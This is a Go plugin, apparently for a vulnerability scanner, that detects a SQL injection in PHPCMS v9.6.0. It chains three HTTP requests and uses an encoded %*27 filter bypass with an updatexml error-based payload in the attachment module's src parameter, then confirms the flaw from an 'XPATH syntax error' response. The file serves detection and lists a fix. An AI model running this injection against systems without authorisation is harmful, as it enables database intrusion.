//go:build ignore

// @meta:Name=PHPCMS v9.6.0 wap 模块 SQL 注入（三步 Cookie 链）
// @meta:Level=high
// @meta:Description=PHPCMS v9.6.0 的过滤函数对 %*27（编码绕过序列）处理不严谨，导致 attachment 模块 swfupload_json 接口的 src 参数存在 SQL 注入：需先访问 wap 模块 init 拿会话 Cookie，再把会话值作为 userid_flash 参数触发注入，注入结果存入 att_json Cookie，最终通过 content 模块 down 接口的 a_k 参数触发报错回显。
// @meta:Description+=本 POC 三步链路：init 请求取最后一个 Cookie 值作 userid_flash 提交注入请求（updatexml 报错注入，回显 version() 无实际数据读取），取注入响应的 att_json Cookie 拼接到 /index.php?m=content&c=down&a_k= 触发；判定依据为最终响应出现 XPATH syntax error 报错特征。
// @meta:Solution=升级 PHPCMS 到官方修复版本；对 src 参数中的 %*27 等编码绕过序列做规范化过滤，waf 过滤函数需在解码后重复执行。
// @meta:Lang=php
// @meta:Tags=sqli
// @meta:Confidence=85
// @meta:TestDepth=single-domain
// @meta:DefaultLanguage=cn
// @meta:Name.en=PHPCMS v9.6.0 WAP Module SQL Injection (three-step cookie chain)
// @meta:Description.en=PHPCMS v9.6.0 mishandles the %*27 bypass sequence, allowing SQL injection in the swfupload_json src parameter. The chain: fetch a session cookie from wap init, submit it as userid_flash to trigger the injection (updatexml error-based echoing version() only), then pass the resulting att_json cookie as a_k to the down endpoint. Detection: XPATH syntax error in the final response.
// @meta:Solution.en=Apply the vendor patch; normalize encoded bypass sequences and re-run filtering after decoding.

package main

import (
	"scan"
)

// baseURL 从 Flow.URL 提取 scheme://host[:port]
func baseURL(raw string) string {
	scheme := scan.URLScheme(raw)
	hp := scan.RegexExtract(raw, "^[a-zA-Z][a-zA-Z0-9+.-]*://([^/?#]+)")
	if hp == "" {
		return ""
	}
	return scheme + "://" + hp
}

// lastCookieValue 取 Cookie 列表最后一项的值部分
func lastCookieValue(cs []string) string {
	if len(cs) == 0 {
		return ""
	}
	last := cs[len(cs)-1]
	parts := scan.Split(last, "=")
	if len(parts) < 2 {
		return ""
	}
	// 值本身可能含 =，把第一段之后的内容重新拼接
	return scan.Join(parts[1:], "=")
}

func main() {
	base := baseURL(scan.Flow.URL)
	if base == "" {
		return
	}

	// 步骤1：访问 wap 模块 init 拿会话 Cookie
	resp := scan.HTTP("GET", base+"/index.php?m=wap&c=index&a=init&siteid=1", nil, "")
	if resp.Error != "" || resp.StatusCode == 0 {
		return
	}
	ck := lastCookieValue(resp.Cookies)
	if ck == "" {
		return
	}

	// 步骤2：把会话值作为 userid_flash 提交 swfupload_json 注入（updatexml 报错注入仅回显 version()）
	// %25*27 在服务端解码后即原始绕过序列 %*27（%* 不是合法的 URL 转义，直接写会被客户端 URL 解析拒绝）
	injURL := base + "/index.php?m=attachment&c=attachments&a=swfupload_json&aid=1&src=%26id=%25*27%20and%20updatexml%281%2Cconcat%281%2C%28version%28%29%29%29%2C1%29%23%26m%3D1%26f%3Dhaha%26modelid%3D2%26catid%3D7%26"
	resp2 := scan.HTTP("POST", injURL, map[string]string{
		"Content-Type": "application/x-www-form-urlencoded",
	}, "userid_flash="+ck)
	if resp2.Error != "" || resp2.StatusCode == 0 {
		return
	}
	att := lastCookieValue(resp2.Cookies)
	if att == "" {
		return
	}

	// 步骤3：用注入得到的 att_json 作为 a_k 触发报错回显
	url3 := base + "/index.php?m=content&c=down&a_k=" + att
	resp3 := scan.HTTP("GET", url3, nil, "")
	if resp3.Error != "" || resp3.StatusCode == 0 {
		return
	}

	if scan.Contains(resp3.Body, "XPATH syntax error") {
		scan.Report(scan.VulnFinding{
			Name:     "PHPCMS v9.6.0 SQL注入",
			Detail:   "过滤函数对 %*27 编码绕过序列处理不严谨，wap/attachment 链路三步 Cookie 传递后经 content down 接口触发 updatexml 报错注入（本次注入仅回显 version()，未读取业务数据）",
			Evidence: "GET /index.php?m=content&c=down&a_k=<att_json> 响应包含 XPATH syntax error",
			Level:    "high",
			URL:      url3,
		})
	}
}
